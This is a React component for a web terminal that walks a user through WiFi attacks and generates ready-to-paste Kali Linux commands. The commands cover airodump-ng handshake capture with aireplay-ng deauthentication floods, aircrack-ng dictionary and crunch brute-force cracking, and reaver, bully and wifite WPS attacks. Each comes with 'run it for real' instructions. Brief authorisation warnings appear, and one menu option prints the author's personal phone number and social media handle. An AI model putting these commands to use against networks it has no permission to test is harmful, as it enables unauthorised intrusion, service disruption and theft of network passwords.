import { useState, useEffect, useRef, useCallback } from 'react'
import { OPTIONS, CHARSET_OPTIONS, TOOL_OPTIONS, ATTACK_OPTIONS } from '../data/options.js'

const mkId = (prefix) => `${prefix}-${Date.now()}-${Math.random().toString(36).slice(2, 8)}`

export default function Terminal({ onBootDone }) {
  const [lines, setLines] = useState(() => [
    { id: mkId('l'), text: '[*] Wifi-Hacking.py — Real Mode', color: 'green' },
    { id: mkId('l'), text: '[*] Every option builds the REAL command used on Kali Linux.', color: 'green' },
    { id: mkId('l'), text: '[*] Answer the prompts, then copy the command to a Kali terminal with a', color: 'yellow' },
    { id: mkId('l'), text: '[*] monitor-mode WiFi adapter. Run it there and the tool works for real.', color: 'yellow' },
    { id: mkId('l'), text: '' },
  ])
  const [prompt, setPrompt] = useState('choice')
  const [pending, setPending] = useState({ type: 'choice' })
  const [busy, setBusy] = useState(true)
  const [input, setInput] = useState('')
  const [copiedId, setCopiedId] = useState(null)
  const scrollRef = useRef(null)
  const inputRef = useRef(null)

  useEffect(() => {
    const el = scrollRef.current
    if (el) el.scrollTop = el.scrollHeight
  }, [lines])

  const print = useCallback((text, color = 'white', isCmd = false) => {
    setLines((prev) => [...prev, { id: mkId('l'), text, color, isCmd }])
  }, [])

  const sleep = (ms) => new Promise((r) => setTimeout(r, ms))

  useEffect(() => {
    ;(async () => {
      await sleep(600)
      setBusy(false)
      onBootDone()
    })()
  }, [onBootDone])

  const buildCommand = (id, fields) => {
    const c = (k) => (fields[k] || '').trim()
    switch (id) {
      case 1: return `sudo airmon-ng start ${c('interface')} && sudo airmon-ng check kill`
      case 2: return `sudo airmon-ng stop ${c('interface')} && sudo service network-manager restart`
      case 3: return `sudo airodump-ng ${c('interface')} -M`
      case 4: return `sudo airodump-ng ${c('interface')} --bssid ${c('bssid')} -c ${c('channel')} -w ${c('path')} && sudo xterm -e aireplay-ng -0 ${c('dist')} -a ${c('bssid')} ${c('interface')}`
      case 6: return `sudo aircrack-ng ${c('path')} -w /usr/share/wordlists/rockyou.txt`
      case 7: return `sudo aircrack-ng ${c('path')} -w ${c('wordlist')}`
      case 8: return `crunch ${c('mini')} ${c('max')} ${fields.charset} | sudo aircrack-ng ${c('path')} -e ${c('essid')} -w-`
      case 9: return `crunch ${c('mini')} ${c('max')} ${c('password')} -o ${c('path')}`
      case 10: {
        const a = fields.attack
        if (a === 1) return `sudo reaver -i ${c('interface')} -b ${c('bssid')} -vv`
        if (a === 2) return `sudo bully -b ${c('bssid')} -c ${c('channel')} --pixiewps ${c('interface')}`
        if (a === 3) return `sudo wifite`
        if (a === 4) return `sudo reaver -i ${c('interface')} -b ${c('bssid')} -K`
        return ''
      }
      case 11: return `sudo airodump-ng -M --wps ${c('interface')}`
      default: return ''
    }
  }

  const flows = {
    1: [{ key: 'interface', label: 'Enter the interface:(Default(wlan0/wlan1))' }],
    2: [{ key: 'interface', label: 'Enter the interface:(Default(wlan0mon/wlan1mon))' }],
    3: [{ key: 'interface', label: 'Enter the interface:(Default >> (wlan0mon/wlan1mon))' }],
    4: [
      { key: 'interface', label: 'Enter the interface:(Default >>(wlan0mon/wlan1mon))' },
      { key: 'bssid', label: 'Enter the bssid of the target?' },
      { key: 'channel', label: 'Enter the channel of the network?' },
      { key: 'path', label: 'Enter the path of the output file ?' },
      { key: 'dist', label: 'Enter the number of the packets [1-10000] ( 0 for unlimited number)' },
    ],
    6: [{ key: 'path', label: 'Enter the path of the handshake file ?' }],
    7: [
      { key: 'path', label: 'Enter the path of the handshake file ?' },
      { key: 'wordlist', label: 'Enter the path of the wordlist ?' },
    ],
    8: [
      { key: 'essid', label: "Enter the essid of the network ?(use 'the name of the network')" },
      { key: 'path', label: 'Enter the path of the handshake file ?' },
      { key: 'mini', label: 'Enter the minimum length of the password (8/64)?' },
      { key: 'max', label: 'Enter the maximum length of the password (8/64)?' },
    ],
    9: [
      { key: 'mini', label: 'Enter the minimum length of the password (8/64)?' },
      { key: 'max', label: 'Enter the maximum length of the password (8/64)?' },
      { key: 'path', label: 'Enter the path of the output file?' },
      { key: 'password', label: 'Enter what you want the password contain ?' },
    ],
    10: [],
    11: [{ key: 'interface', label: 'Enter the interface to start ?(Default(Wlan0mon/Wlan1mon)' }],
  }

  const NOTES = {
    1: [
      'WHAT IT DOES: switches your wireless card into monitor mode so it can',
      'capture traffic from nearby networks, and stops services that interfere.',
      'RUN IT ON: Kali/Parrot/BlackArch with a monitor-capable adapter (e.g. with',
      'an Atheros or Ralink chip). Plug the adapter in, check its name with',
      '"ip link" (wlan0/wlan1) and use that as the interface. Run as root (sudo).',
    ],
    2: [
      'WHAT IT DOES: turns monitor mode off and restarts network-manager so your',
      'card works normally again (wifi, scanning, connecting).',
    ],
    3: [
      'WHAT IT DOES: live-scans every channel and lists nearby networks with',
      'their BSSID, channel, encryption and signal strength. Watch the output,',
      'press CTRL+C when you have what you need. Use the BSSID and channel it',
      'shows for the handshake attack (option 4).',
    ],
    4: [
      'WHAT IT DOES: locks onto one network, captures its WPA handshake into a',
      'capture file, and (in a second window) sends deauthentication packets to',
      'force a client to reconnect so the handshake appears. This is the real',
      'attack the original script runs — only use it on networks you own or have',
      'written permission to test.',
      'NEEDS: monitor mode already enabled (option 1). Stop when you see',
      '"WPA handshake: <bssid>" in the output, then CTRL+C.',
    ],
    6: [
      'WHAT IT DOES: tests every password in the rockyou.txt wordlist (14 million',
      'passwords) against the handshake you captured. If the WiFi password is in',
      'the list, aircrack prints KEY FOUND and shows it.',
      'NEEDS: the .cap handshake file. On Kali, rockyou.txt lives at',
      '/usr/share/wordlists/rockyou.txt (unzip it first if it is still .gz).',
    ],
    7: [
      'WHAT IT DOES: same as option 6 but with any wordlist you choose. Bigger,',
      'targeted wordlists have a far better chance than rockyou alone.',
    ],
    8: [
      'WHAT IT DOES: generates every possible password of the lengths and',
      'characters you pick (with crunch) and tests them against the handshake',
      'live. This is brute force — it can take hours to years depending on the',
      'password, as the original script warns.',
    ],
    9: [
      'WHAT IT DOES: builds a wordlist file with crunch from the characters and',
      'lengths you choose. You can then feed that file to option 7.',
      'WARNING: long lengths over big charsets create terabytes of data —',
      'crunch prints the exact size before writing.',
    ],
    11: [
      'WHAT IT DOES: scans for networks with WPS enabled and shows whether WPS',
      'is locked. Networks with WPS unlocked are targets for option 10.',
      'NEEDS: monitor mode enabled (option 1).',
    ],
  }

  const resetMenu = () => {
    setPrompt('choice')
    setPending({ type: 'choice' })
  }

  const copyLine = async (id, text) => {
    try {
      await navigator.clipboard.writeText(text)
      setCopiedId(id)
      setTimeout(() => setCopiedId(null), 1600)
    } catch {
      setCopiedId(null)
    }
  }

  const showRealCommand = async (id, fields, extraNote) => {
    setBusy(true)
    const cmd = buildCommand(id, fields)
    print('')
    print('──────────────────────────────────────────────────────────', 'dim')
    print('$ ' + cmd, 'cyan', true)
    const notes = [...(NOTES[id] || []), ...(extraNote || [])]
    for (const n of notes) print(n, 'white')
    print('HOW TO RUN FOR REAL:', 'green')
    print('  1. Click the COPY button above to copy the command.')
    print('  2. Open a root terminal on Kali Linux (or any Linux with the aircrack-ng suite).')
    print('  3. Paste and press Enter — the tool runs with real hardware, real packets, real results.')
    print('──────────────────────────────────────────────────────────', 'dim')
    setBusy(false)
    resetMenu()
  }

  const submitCurrent = async (raw) => {
    const value = raw.trim()
    if (pending.type === 'choice') {
      const n = parseInt(value, 10)
      if (Number.isNaN(n) || !OPTIONS.some((o) => o.id === n)) {
        print('Not Found', 'red')
        return
      }
      print(value)
      setBusy(true)
      await sleep(300)
      if (n === 0) {
        print(
          'Hi.\nMy Name is 4nk17, A Ethical Hacker,Bug Bounty Hunter,Currently Working as Cyber Security Researcher.\nyou can find on Instagram\n\nhttps://www.instagram.com/ankit_kanojiiya/\n\nContack me +919768367597\n\nFeel Free To Contact,',
          'green'
        )
        setBusy(false)
        resetMenu()
        return
      }
      if (n === 5) {
        print('1) Aircrack-ng                          17) kalibrate-rtl')
        print('2) Asleap                               18) KillerBee')
        print('3) Bluelog                              19) Kismet')
        print('4) BlueMaho                             20) mdk3')
        print('5) Bluepot                              21) mfcuk')
        print('6) BlueRanger                           22) mfoc')
        print('7) Bluesnarfer                          23) mfterm')
        print('8) Bully                                24) Multimon-NG')
        print('9) coWPAtty                             25) PixieWPS')
        print('10) crackle                             26) Reaver')
        print('11) eapmd5pass                          27) redfang')
        print('12) Fern Wifi Cracker                   28) RTLSDR Scanner')
        print('13) Ghost Phisher                       29) Spooftooph')
        print('14) GISKismet                           30) Wifi Honey')
        print('15) Wifitap                             31) gr-scan')
        print('16) Wifite                              32) Back to main menu')
        print('90) airgeddon')
        print('91) wifite v2')
        print('')
        print('0)install all wireless tools')
        setPrompt('wireless tools')
        setPending({ type: 'wire' })
        setBusy(false)
        return
      }
      if (n === 10) {
        print('1)Reaver')
        print('2)Bully')
        print('3)wifite (Recommeneded)')
        print('4)PixieWps')
        print('')
        print('0) Back to Main Menu')
        print('')
        print('Choose the kind of the attack(External WIFI Adapter Require) ?', 'yellow')
        setPrompt('attack')
        setPending({ type: 'attack' })
        setBusy(false)
        return
      }
      const flow = flows[n]
      if (flow && flow.length > 0) {
        setPrompt(flow[0].label)
        setPending({ type: 'field', choice: n, index: 0, fields: {} })
        setBusy(false)
        return
      }
      await showRealCommand(n, {})
      return
    }
    if (pending.type === 'wire') {
      const n = parseInt(value, 10)
      if (Number.isNaN(n) || !TOOL_OPTIONS.some((o) => o.id === n)) {
        print('Not Found', 'red')
        return
      }
      print(value)
      setBusy(true)
      await sleep(300)
      const tool = TOOL_OPTIONS.find((o) => o.id === n)
      let cmd
      if (n === 90) {
        cmd = 'sudo apt-get update && sudo apt-get install -y git && git clone https://github.com/v1s1t0r1sh3r3/airgeddon.git'
      } else if (n === 91) {
        cmd = 'sudo apt-get update && sudo apt-get install -y git && git clone https://github.com/derv82/wifite2.git'
      } else {
        cmd = `sudo apt-get update && sudo apt-get install -y ${tool.pkg}`
      }
      print('')
      print('──────────────────────────────────────────────────────────', 'dim')
      print('$ ' + cmd, 'cyan', true)
      print(`WHAT IT DOES: installs ${tool.name} on your Linux system.`, 'white')
      print('HOW TO RUN FOR REAL:', 'green')
      print('  1. Click COPY above, paste in a Kali terminal, press Enter.')
      print('  2. Once installed, the tool is a real binary on your system — ready to use.', 'white')
      print('──────────────────────────────────────────────────────────', 'dim')
      setBusy(false)
      resetMenu()
      return
    }
    if (pending.type === 'attack') {
      const n = parseInt(value, 10)
      if (Number.isNaN(n) || !ATTACK_OPTIONS.some((o) => o.id === n)) {
        print('Not Found', 'red')
        return
      }
      print(value)
      setBusy(true)
      await sleep(300)
      if (n === 0) {
        setBusy(false)
        resetMenu()
        return
      }
      if (n === 3) {
        await showRealCommand(10, { attack: 3 }, [
          'NOTE: wifite automates the whole attack — it scans, picks targets,',
          'captures handshakes and cracks them in one run.',
        ])
        return
      }
      const extras = n === 2 ? [{ key: 'channel', label: 'Enter the channel of the network ?' }] : []
      const base =
        n === 1
          ? [
              { key: 'interface', label: 'Enter the interface to start ?(Default(Wlan0mon/Wlan1mon))' },
              { key: 'bssid', label: 'Enter the bssid of the network ?' },
            ]
          : [
              { key: 'interface', label: 'Enter the interface to start ?(Default(Wlan0mon/Wlan1mon)' },
              { key: 'bssid', label: 'Enter the bssid of the network ?' },
            ]
      const all = [...base, ...extras]
      setPrompt(all[0].label)
      setPending({ type: 'attackField', choice: n, index: 0, fields: {}, steps: all })
      setBusy(false)
      return
    }
    if (pending.type === 'field' || pending.type === 'attackField') {
      const isAttack = pending.type === 'attackField'
      const steps = isAttack ? pending.steps : flows[pending.choice]
      const fields = { ...pending.fields, [steps[pending.index].key]: value }
      print(value)
      const next = pending.index + 1
      if (next < steps.length) {
        setPrompt(steps[next].label)
        setPending({ ...pending, index: next, fields })
        return
      }
      if (isAttack) {
        const n = pending.choice
        await showRealCommand(10, { ...fields, attack: n }, [
          'WHAT IT DOES: runs a real WPS attack against the router — PixieDust or',
          'PIN brute force — and prints the WPA password when it succeeds.',
          'ONLY use this on routers you own or are authorized to test.',
        ])
        return
      }
      if (pending.choice === 8) {
        setPrompt('charset')
        setPending({ type: 'charset', fields })
        return
      }
      await showRealCommand(pending.choice, fields)
      return
    }
    if (pending.type === 'charset') {
      const n = parseInt(value, 10)
      if (Number.isNaN(n) || !CHARSET_OPTIONS.some((o) => o.id === n)) {
        print('Not Found', 'red')
        return
      }
      print(value)
      setBusy(true)
      await sleep(300)
      if (n === 12) {
        print('Enter you Own Words and numbers')
        setPrompt('custom chars')
        setPending({ type: 'customCharset', fields: pending.fields })
        setBusy(false)
        return
      }
      const opt = CHARSET_OPTIONS.find((o) => o.id === n)
      const fields = { ...pending.fields, charset: opt.chars }
      await showRealCommand(8, fields)
      return
    }
    if (pending.type === 'customCharset') {
      print(value)
      const fields = { ...pending.fields, charset: value }
      await showRealCommand(8, fields)
      return
    }
  }

  const onSubmit = (e) => {
    e.preventDefault()
    if (busy) return
    const raw = input
    setInput('')
    submitCurrent(raw)
  }

  useEffect(() => {
    const onChoice = (e) => {
      if (!e.detail) return
      submitCurrentRef.current(String(e.detail))
    }
    window.addEventListener('wh:choice', onChoice)
    return () => window.removeEventListener('wh:choice', onChoice)
  }, [])

  const submitCurrentRef = useRef(submitCurrent)
  useEffect(() => {
    submitCurrentRef.current = submitCurrent
  }, [submitCurrent])

  return (
    <div className="terminal" ref={scrollRef} onClick={() => inputRef.current && inputRef.current.focus()}>
      {lines.map((l) => (
        <div key={l.id} className="term-line-row">
          <pre className={'term-line ' + (l.color || 'white')}>{l.text}</pre>
          {l.isCmd && (
            <button
              className={'copy-btn' + (copiedId === l.id ? ' copied' : '')}
              onClick={(e) => {
                e.stopPropagation()
                copyLine(l.id, l.text.slice(2))
              }}
            >
              {copiedId === l.id ? 'Copied' : 'Copy'}
            </button>
          )}
        </div>
      ))}
      {busy && <pre className="term-line dim">...</pre>}
      {!busy && (
        <form onSubmit={onSubmit} className="term-input-row">
          <span className="term-prompt">{prompt} : !# </span>
          <input
            ref={inputRef}
            value={input}
            autoFocus
            onChange={(e) => setInput(e.target.value)}
            className="term-input"
            placeholder={pending.type === 'choice' ? 'enter a choice, or click a button' : ''}
          />
        </form>
      )}
    </div>
  )
}
